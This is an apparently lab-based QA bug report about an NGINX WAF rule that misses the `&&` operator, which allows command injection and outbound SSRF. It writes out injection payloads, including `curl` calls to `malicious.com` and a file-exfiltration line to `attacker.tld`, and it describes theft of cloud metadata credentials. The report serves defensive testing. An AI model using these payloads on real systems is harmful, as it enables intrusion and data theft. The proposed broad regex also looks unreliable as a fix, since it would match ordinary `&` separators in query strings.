# BUG-004 — WAF command-injection regex does not recognize `&&` operator, enabling outbound SSRF

| Field | Value |
|---|---|
| **Bug ID** | BUG-004 |
| **Reporter** | QA |
| **Date filed** | 2026-05-31 |
| **Status** | Open — confirmed reproducible |
| **Component** | NGINX WAF — command-injection signature map |
| **Linked requirement** | [REQ-004](../requirements.md#req-004) |
| **Linked test case** | [TC-023](../test-cases.md#tc-023--command-injection--conjunction-known-bypass) |
| **Severity** | Critical |
| **Priority** | P1 |
| **CVSS v3.1 vector** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:L` |
| **CVSS base score** | **9.6 (Critical)** |
| **CWE** | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) — Improper Neutralization of Special Elements used in an OS Command; also [CWE-918](https://cwe.mitre.org/data/definitions/918.html) — Server-Side Request Forgery |
| **OWASP Top 10 (2021)** | A03 — Injection; A10 — Server-Side Request Forgery |

## Environment

- Docker Compose project: `nginx-security-lab-node`
- Endpoint under test: `GET /ping?host=<payload>` → `backend/server.js:160`
- Test host: `http://localhost:8080`

## Summary

The command-injection signature map at `nginx/conf/nginx.conf:58-64` recognizes the shell separators `;`, `|`, backticks, and `$()`. It does **not** recognize the conditional-execution operator `&&` (logical AND in shell), nor its counterpart `||` (logical OR). Both operators allow chained command execution. Combined with the `curl` binary — also an allowlist member, but the WAF only matches `curl` when it follows a `;` separator — an attacker can issue arbitrary outbound HTTP requests from the backend container to internal services or attacker-controlled infrastructure, achieving Server-Side Request Forgery.

## Reproduction steps

**Preconditions:** lab running; the backend container has outbound network access (default for `bridge` network).

```bash
curl -i "http://localhost:8080/ping?host=localhost%20%26%26%20curl%20http%3A%2F%2Fmalicious.com"
```

URL-decoded payload: `localhost && curl http://malicious.com`.

## Expected result

HTTP 403, response body:
```json
{"error": "Command Injection Detected", "blocked": true}
```

## Actual result

HTTP 200 (with a non-zero exit from `curl` because `malicious.com` does not resolve; in a real engagement an attacker controls the destination). Response body (truncated):
```json
{
  "host": "localhost && curl http://malicious.com",
  "command": "ping -c 1 localhost && curl http://malicious.com",
  "output": "PING localhost (127.0.0.1) ...",
  "error": "curl: (6) Could not resolve host: malicious.com\n"
}
```

The backend container *attempted* an outbound HTTP request to the attacker-supplied URL. In a network where the destination resolves and is reachable, the request would succeed silently.

## Evidence

- `attack_results.json`: `{ "attack_type": "Command Injection", "payload": "localhost && curl http://malicious.com", "status_code": 200, "blocked": false }`.
- `nginx/logs/security_events.log`: no entry — WAF did not fire.
- Backend container stdout: `[VULN] Executing command: ping -c 1 localhost && curl http://malicious.com`.

## Impact and exploitability

CVSS scope is **Changed (S:C)** because the vulnerability in NGINX's filter layer allows an attacker to compromise the *separate* backend container's network identity and outbound reach.

- **Confidentiality (High):** Exfiltrate arbitrary backend filesystem content by chaining: `localhost && curl -d @/etc/hostname http://attacker.tld/`. Probe internal-network services (cloud metadata endpoints `169.254.169.254`, internal admin UIs, database ports on other containers).
- **Integrity (High):** Achieve writes against internal endpoints (e.g., POST to an internal admin API); on cloud platforms, exfiltrate IAM credentials from the instance metadata service and pivot.
- **Availability (Low):** Loop construction (`&&` repeated) could exhaust the container's process limits.

This is the highest-severity defect in the bundle because it both **bypasses the WAF rule** *and* **achieves cross-container effects** (the bug is in NGINX's filtering, the consequence is in the backend's outbound network).

## Suggested fix

The single highest-leverage regex change. Update `nginx/conf/nginx.conf:60-63` to:

```nginx
map $args $command_injection {
    default 0;
    "~*[;&|]{1,2}\s*\S+" 1;   # match ;, &&, ||, |, ; etc. — any 1-2 separator chars
    "~*`.*`" 1;
    "~*\$\(.*\)" 1;
    "~*\$\{.*\}" 1;
}
```

The character class `[;&|]{1,2}` matches `;`, `&`, `&&`, `||`, `|`, `;;`, etc. — every common shell-chaining construct in one expression. Combined with `\s*\S+`, this catches **any** attempted chained command without requiring a binary allowlist.

Independent of the WAF, `backend/server.js:154-176` should switch from `exec(`ping -c 1 ${host}`)` to `execFile('ping', ['-c', '1', host])` after validating `host` against `^[a-zA-Z0-9.\-]+$`. The former is unsafe even with a perfect WAF in front of it.

## References

- README: "Known WAF Gaps" enumerates this payload.
- OWASP SSRF cheat sheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
- HackTricks — command-injection chaining operators reference.
